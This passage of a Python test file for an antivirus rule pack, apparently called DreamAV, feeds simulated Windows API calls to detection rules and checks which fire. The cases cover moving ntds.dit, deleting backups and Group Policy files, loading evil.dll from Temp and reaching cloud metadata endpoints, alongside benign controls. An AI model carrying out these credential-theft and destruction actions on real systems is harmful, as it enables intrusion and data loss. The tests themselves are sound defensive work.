          "file_target": r"C:\Users\Public\SOFTWARE"},
         "dreamav.api.impact.move_regback_hives_sensitive"),
        ("DeleteFileW", {"file_path": r"C:\Windows\System32\GroupPolicy\Machine\Registry.pol"},
         "dreamav.api.defense_evasion.delete_group_policy_disk_high_risk"),
        ("MoveFileExW",
         {"file_path": r"C:\Windows\System32\GroupPolicy\Machine\Registry.pol",
          "file_target": r"C:\Users\Public\Registry.pol"},
         "dreamav.api.defense_evasion.move_group_policy_disk_high_risk"),
        ("DeleteFileW", {"file_path": r"C:\Windows\System32\Tasks\EvilTask"},
         "dreamav.api.defense_evasion.delete_scheduled_task_file_high_risk"),
        ("MoveFileExW",
         {"file_path": r"C:\Windows\System32\Tasks\EvilTask",
          "file_target": r"C:\Users\Public\EvilTask"},
         "dreamav.api.defense_evasion.move_scheduled_task_file_high_risk"),
        ("DeleteFileW",
         {"file_path": r"C:\Windows\System32\CatRoot2\{F750E6C3-38EE-11D1-85E5-00C04FC295EE}\catdb"},
         "dreamav.api.defense_tamper.delete_catroot2_high_risk"),
        ("DeleteFileW", {"file_path": r"C:\Windows\System32\wbem\Repository\OBJECTS.DATA"},
         "dreamav.api.defense_tamper.delete_wbem_repository_high_risk"),
        ("DeleteFileW", {"file_path": r"C:\System Volume Information\eviltmp.dat"},
         "dreamav.api.impact.delete_system_volume_information_high_risk"),
        ("DeleteFileW", {"file_path": r"D:\WindowsImageBackup\PC\Backup.vhdx"},
         "dreamav.api.impact.delete_windows_image_backup_high_risk"),
        ("MoveFileExW",
         {"file_path": r"D:\WindowsImageBackup\PC\Backup.vhdx",
          "file_target": r"C:\Users\Public\Backup.vhdx"},
         "dreamav.api.impact.move_windows_image_backup_high_risk"),
        ("DeleteFileW", {"file_path": r"C:\Windows\NTDS\ntds.dit"},
         "dreamav.api.impact.delete_ntds_database_sensitive"),
        ("MoveFileExW",
         {"file_path": r"C:\Windows\NTDS\ntds.dit",
          "file_target": r"C:\Users\Public\ntds.dit"},
         "dreamav.api.credential_access.move_ntds_database_sensitive"),
        # 13.5 管道 / 模块 / 云元数据
        ("CreateFileW", {"pipe_name": r"\\.\pipe\protected_storage"},
         "dreamav.api.lateral_movement.pipe_open_protected_storage_high_risk"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\protected_storage"},
         "dreamav.api.lateral_movement.pipe_create_protected_storage_untrusted"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\cryptsvc"},
         "dreamav.api.lateral_movement.pipe_open_cryptsvc_high_risk"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\cryptsvc"},
         "dreamav.api.lateral_movement.pipe_create_cryptsvc_untrusted"),
        ("CreateFileW", {"pipe_name": r"\\.\pipe\docker_engine"},
         "dreamav.api.lateral_movement.pipe_open_docker_engine_high_risk"),
        ("CreateNamedPipeW", {"image": TOOLS_APP, "pipe_name": r"\\.\pipe\docker_engine"},
         "dreamav.api.lateral_movement.pipe_create_docker_engine_untrusted"),
        ("LdrLoadDll", {"image": TOOLS_APP, "module": r"C:\Windows\Temp\evil.dll"},
         "dreamav.api.persistence.module_load_windows_temp_block"),
        ("LdrLoadDll", {"module": r"C:\Users\Public\DreamAV\evil.dll"},
         "dreamav.api.defense_tamper.module_load_dreamav_impersonation_suspicious"),
        ("WinHttpConnect", {"network_host": "169.254.169.254", "network_port": 80},
         "dreamav.api.credential_access.connect_cloud_metadata_high_risk"),
        ("WinHttpConnect",
         {"image": TOOLS_APP, "network_host": "169.254.170.2", "network_port": 80},
         "dreamav.api.credential_access.connect_cloud_metadata_non_appdata"),
    ],
)
def test_rulepack_matches_fifth_wave_behaviors(api: str, kwargs: dict[str, Any],
                                               expected: str):
    matched = _matched(_ctx(api, **kwargs))
    assert expected in matched, sorted(matched)


@pytest.mark.parametrize(
    ("api", "kwargs", "unexpected"),
    [
        # 受信 Program Files 进程读取浏览器/安全进程属于正常安全软件行为。
        ("ReadProcessMemory", {"image": PROGRAM_FILES_APP, "target_image": CHROME_PROC},
         "dreamav.api.credential_access.read_browser_memory_high_risk"),
        ("ReadProcessMemory", {"image": PROGRAM_FILES_APP, "target_image": DREAMAV},
         "dreamav.api.defense_tamper.read_dreamav_memory_sensitive"),
        ("VirtualAllocEx",
         {"image": PROGRAM_FILES_APP, "target_image": DREAMAV, "protection": 0x40},
         "dreamav.api.defense_tamper.alloc_dreamav_exec_sensitive"),
        ("VirtualAllocEx",
         {"image": PROGRAM_FILES_APP, "target_image": CHROME_PROC, "protection": 0x40},
         "dreamav.api.memory_injection.alloc_exec_browser_high_risk"),
        ("OpenProcessToken", {"image": PROGRAM_FILES_APP, "target_image": CHROME_PROC},
         "dreamav.api.credential_access.open_browser_token_high_risk"),
        # 正常管理命令/查询不应命中高置信度命令行规则。
        ("CreateProcessW", {"image": PROGRAM_FILES_APP,
                            "command_line": "auditpol.exe /get /category:*"},
         "dreamav.api.defense_evasion.cmd_auditpol_disable_all"),
        ("CreateProcessW", {"image": PROGRAM_FILES_APP, "command_line": "bcdedit.exe /enum"},
         "dreamav.api.defense_evasion.cmd_bcdedit_hypervisorlaunchtype_off"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r"diskshadow.exe /s C:\Program Files\Vendor\script.txt"},
         "dreamav.api.impact.cmd_diskshadow_script_suspicious"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r"powershell.exe -WindowStyle Hidden -File C:\Program Files\Vendor\update.ps1"},
         "dreamav.api.defense_evasion.cmd_powershell_hidden_suspicious_target"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r"schtasks.exe /create /tn Backup /tr 'C:\Program Files\Vendor\backup.exe' /sc daily"},
         "dreamav.api.persistence.cmd_schtasks_create_system_suspicious"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r"curl.exe -o C:\Users\Public\a.exe https://vendor.example/a.exe"},
         "dreamav.api.command_and_control.cmd_curl_upload_suspicious"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP,
          "command_line": r'reg.exe add "HKCU\Software\Vendor\App" /v Theme /d 0 /f'},
         "dreamav.api.persistence.cmd_reg_add_ifeo_debugger"),
        ("CreateProcessW",
         {"image": PROGRAM_FILES_APP, "command_line": r"regsvr32.exe C:\Program Files\Vendor\a.dll"},
         "dreamav.api.execution.cmd_regsvr32_temp_dll"),
        # 正常注册表配置（非恶意值/可信路径写入）不触发第五轮规则。
        ("RegSetValueExW",
         {"registry_path": r"HKCU\Software\Microsoft\Office\16.0\Excel\Security",
          "value_name": "VBAWarnings", "value_data": "2", "image": TOOLS_APP},
         "dreamav.api.defense_evasion.reg_office_vbawarnings_enable_all"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\PowerShell\1\ShellIds\Microsoft.PowerShell",
          "value_name": "ExecutionPolicy", "value_data": "RemoteSigned", "image": TOOLS_APP},
         "dreamav.api.defense_evasion.reg_powershell_executionpolicy_bypass"),
        ("RegSetValueExW",
         {"registry_path": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Features",
          "value_name": "TamperProtection", "value_data": "5", "image": TOOLS_APP},
         "dreamav.api.defense_evasion.reg_defender_tamper_protection_disable"),
        # 受信 Program Files 进程清理自身策略/计划任务/备份目录不触发高风险目录规则。
        ("DeleteFileW",
         {"image": PROGRAM_FILES_APP,
          "file_path": r"C:\Windows\System32\GroupPolicy\Machine\Registry.pol"},
         "dreamav.api.defense_evasion.delete_group_policy_disk_high_risk"),
        ("DeleteFileW",
         {"image": PROGRAM_FILES_APP, "file_path": r"C:\Windows\System32\Tasks\VendorTask"},
         "dreamav.api.defense_evasion.delete_scheduled_task_file_high_risk"),
        ("DeleteFileW",
         {"image": PROGRAM_FILES_APP, "file_path": r"C:\Windows\System32\config\RegBack\SOFTWARE"},
         "dreamav.api.impact.delete_regback_hives_sensitive"),
        ("DeleteFileW",
         {"image": PROGRAM_FILES_APP, "file_path": r"C:\Windows\NTDS\ntds.dit"},
         "dreamav.api.impact.delete_ntds_database_sensitive"),
        # 受信程序连接 Docker/系统命名管道、从 Windows Temp 加载模块属于正常服务行为。
        ("CreateFileW",
         {"image": PROGRAM_FILES_APP, "pipe_name": r"\\.\pipe\docker_engine"},
         "dreamav.api.lateral_movement.pipe_open_docker_engine_high_risk"),
        ("CreateNamedPipeW",
         {"image": PROGRAM_FILES_APP, "pipe_name": r"\\.\pipe\protected_storage"},
         "dreamav.api.lateral_movement.pipe_create_protected_storage_untrusted"),
        ("LdrLoadDll",
         {"image": PROGRAM_FILES_APP, "module": r"C:\Windows\Temp\vendor.dll"},
         "dreamav.api.persistence.module_load_windows_temp_block"),
        # 受信云管理工具访问实例元数据不触发第五轮外联规则。
        ("WinHttpConnect",
         {"image": PROGRAM_FILES_APP, "network_host": "169.254.169.254", "network_port": 80},
         "dreamav.api.credential_access.connect_cloud_metadata_high_risk"),
        ("WinHttpConnect",
         {"image": PROGRAM_FILES_APP, "network_host": "169.254.170.2", "network_port": 80},
         "dreamav.api.credential_access.connect_cloud_metadata_non_appdata"),
    ],
)
def test_rulepack_fifth_wave_false_positive_guards(api: str, kwargs: dict[str, Any],
                                                   unexpected: str):
    assert unexpected not in _matched(_ctx(api, **kwargs))


def test_rulepack_fifth_wave_normal_system_calls_stay_clean():
    assert _matched(_ctx("CreateProcessW",
                         image=PROGRAM_FILES_APP,
                         command_line="fltmc.exe filters")) == set()
    assert _matched(_ctx("CreateProcessW",
                         image=PROGRAM_FILES_APP,
                         command_line="wevtutil.exe qe Security /c:1 /rd:true /f:text")) == set()
    assert _matched(_ctx("CreateProcessW",
                         image=PROGRAM_FILES_APP,
                         command_line="sc.exe query windefend")) == set()
    assert _matched(_ctx("RegSetValueExW",
                         image=PROGRAM_FILES_APP,
                         registry_path=r"HKCU\Software\Vendor\App",
                         value_name="Theme", value_data="dark")) == set()
    assert _matched(_ctx("DeleteFileW",
                         image=PROGRAM_FILES_APP,
                         file_path=r"C:\Users\Alice\AppData\Local\Temp\vendor-setup.tmp")) == set()
    # 便携浏览器在 Downloads 打开自身令牌（非跨进程）不触发高风险令牌规则。
    assert "dreamav.api.credential_access.open_browser_token_high_risk" not in _matched(
        _ctx("OpenProcessToken",
             image=r"C:\Users\Alice\Downloads\chrome.exe",
             target_image=CHROME_PROC, pid=1000, target_pid=1000))
    # 便携 Docker CLI / VPN 安装器从 Downloads 运行不触发管道与 Winsock 阻断。
    assert "dreamav.api.lateral_movement.pipe_open_docker_engine_high_risk" not in _matched(
        _ctx("CreateFileW",
             image=r"C:\Users\Alice\Downloads\docker.exe",
             pipe_name=r"\\.\pipe\docker_engine"))
    assert "dreamav.api.persistence.reg_winsock_layered_provider_high_risk" not in _matched(
        _ctx("RegSetValueExW",
             image=r"C:\Users\Alice\Downloads\vpn_setup.exe",
             registry_path=r"HKLM\SYSTEM\CurrentControlSet\Services\WinSock2\Parameters"
                           r"\Protocol_Catalog9\Catalog_Entries\000000000001",
             value_name="PackedCatalogItem", value_data="VendorLSP"))


def test_dll_search_path_rulepack_hits_and_benign_controls():
    risky = "dreamav.api.persistence.dll_search_path_risky_dir"
    relative = "dreamav.api.persistence.dll_search_path_relative"
    assert risky in _matched(_ctx(
        "SetDllDirectoryW", image=PUBLIC, pid=1000, target_pid=1000,
        module=r"C:\Users\Public\plugins"))
    assert risky in _matched(_ctx(
        "AddDllDirectory", image=PUBLIC, pid=1000, target_pid=1000,
        module=r"\\fileserver\share\plugins"))
    assert relative in _matched(_ctx(
        "SetDllDirectoryA", image=PROGRAM_FILES_APP, pid=1000, target_pid=1000,
        module=r"..\plugins"))
    assert relative in _matched(_ctx(
        "AddDllDirectory", image=PROGRAM_FILES_APP, pid=1000, target_pid=1000,
        module=r"C:plugins"))
    for module_path in (r"C:\Windows\System32\plugins", r"C:\Program Files\App\plugins",
                        ""):
        matched = _matched(_ctx(
            "SetDllDirectoryW", image=PROGRAM_FILES_APP, pid=1000, target_pid=1000,
            module=module_path))
        assert risky not in matched
        assert relative not in matched


def test_knowndlls_delete_and_section_process_rulepack_hits_and_controls():
    known_delete = "dreamav.api.persistence.reg_knowndlls_delete_suspicious"
    section_process = "dreamav.api.memory_injection.process_create_section_handle_suspicious"
    known_key = r"HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs"
    assert known_delete in _matched(_ctx(
        "RegDeleteValueW", image=PUBLIC, registry_path=known_key, value_name="version"))
    assert known_delete in _matched(_ctx(
        "NtDeleteKey", image=TOOLS_APP, registry_path=known_key + r"\version"))
    assert known_delete not in _matched(_ctx(
        "RegDeleteValueW", image=r"C:\Windows\System32\services.exe",
        registry_path=known_key, value_name="version"))
    for api_name in ("NtCreateProcess", "NtCreateProcessEx"):
        assert section_process in _matched(_ctx(
            api_name, image=PUBLIC, section_handle=0x1430, pid=1000, target_pid=2000))
    assert section_process not in _matched(_ctx(
        "NtCreateProcessEx", image=r"C:\Windows\System32\smss.exe",
        section_handle=0x1430, pid=1000, target_pid=2000))
    assert section_process not in _matched(_ctx(
        "NtCreateProcessEx", image=PUBLIC, section_handle=0, pid=1000, target_pid=2000))


def test_dll_module_delete_move_link_rulepack_hits_and_controls():
    delete_system = "dreamav.api.persistence.delete_system_dll_module"
    move_system = "dreamav.api.persistence.move_system_dll_module"
    delete_program = "dreamav.api.persistence.delete_program_dll_module"
    move_program = "dreamav.api.persistence.move_program_dll_module"
    link_system = "dreamav.api.persistence.link_dll_into_system_dir"
    link_program = "dreamav.api.persistence.link_dll_into_program_dir"
    sys_dll = r"C:\Windows\System32\version.dll"
    sys_wow_dll = r"C:\Windows\SysWOW64\version.dll"
    prog_dll = r"C:\Program Files\Vendor\App\plugin.dll"
    prog_x86_ocx = r"C:\Program Files (x86)\Vendor\App\plugin.ocx"
    pub_dll = r"C:\Users\Public\fake.dll"

    assert delete_system in _matched(_ctx(
        "DeleteFileW", image=PUBLIC, file_path=sys_dll))
    assert delete_system in _matched(_ctx(
        "DeleteFileW", image=TOOLS_APP, file_path=sys_wow_dll))
    assert delete_system not in _matched(_ctx(
        "DeleteFileW", image=r"C:\Windows\System32\servicing.exe", file_path=sys_dll))
    assert delete_system not in _matched(_ctx(
        "DeleteFileW", image=PROGRAM_FILES_APP, file_path=sys_dll))

    assert move_system in _matched(_ctx(
        "MoveFileExW", image=PUBLIC, file_path=sys_dll, file_target=pub_dll))
    assert move_system not in _matched(_ctx(
        "MoveFileExW", image=r"C:\Windows\System32\servicing.exe",
        file_path=sys_wow_dll, file_target=r"C:\Windows\System32\old.dll"))

    assert delete_program in _matched(_ctx(
        "DeleteFileW", image=PUBLIC, file_path=prog_dll))
    assert delete_program in _matched(_ctx(
        "DeleteFileW", image=APPDATA_APP, file_path=prog_x86_ocx))
    assert delete_program not in _matched(_ctx(
        "DeleteFileW", image=PROGRAM_FILES_APP, file_path=prog_dll))
    assert delete_program not in _matched(_ctx(
        "DeleteFileW", image=r"C:\Windows\System32\trusted.exe", file_path=prog_dll))
    assert move_program in _matched(_ctx(
        "MoveFileExW", image=PUBLIC, file_path=prog_dll, file_target=pub_dll))
    assert move_program not in _matched(_ctx(
        "MoveFileExW", image=PROGRAM_FILES_APP,
        file_path=prog_dll, file_target=r"C:\Program Files\Vendor\App\plugin.bak"))

    for api_name in ("CreateHardLinkW", "CreateSymbolicLinkA"):
        assert link_system in _matched(_ctx(
            api_name, image=PUBLIC, file_path=sys_dll, file_target=pub_dll))
    assert link_system not in _matched(_ctx(
        "CreateHardLinkW", image=r"C:\Windows\System32\trusted.exe",
        file_path=sys_dll, file_target=pub_dll))
    assert link_system not in _matched(_ctx(
        "CreateHardLinkW", image=PROGRAM_FILES_APP, file_path=sys_dll, file_target=pub_dll))
    for api_name in ("CreateSymbolicLinkW", "CreateHardLinkA"):
        assert link_program in _matched(_ctx(
            api_name, image=PUBLIC, file_path=prog_dll, file_target=pub_dll))
    assert link_program in _matched(_ctx(
        "CreateSymbolicLinkW", image=APPDATA_APP,
        file_path=prog_x86_ocx, file_target=pub_dll))
    assert link_program not in _matched(_ctx(
        "CreateHardLinkW", image=PROGRAM_FILES_APP,
        file_path=prog_dll, file_target=r"C:\Program Files\Vendor\App\real.dll"))
    assert link_program not in _matched(_ctx(
        "CreateSymbolicLinkW", image=PUBLIC, file_path=pub_dll, file_target=pub_dll))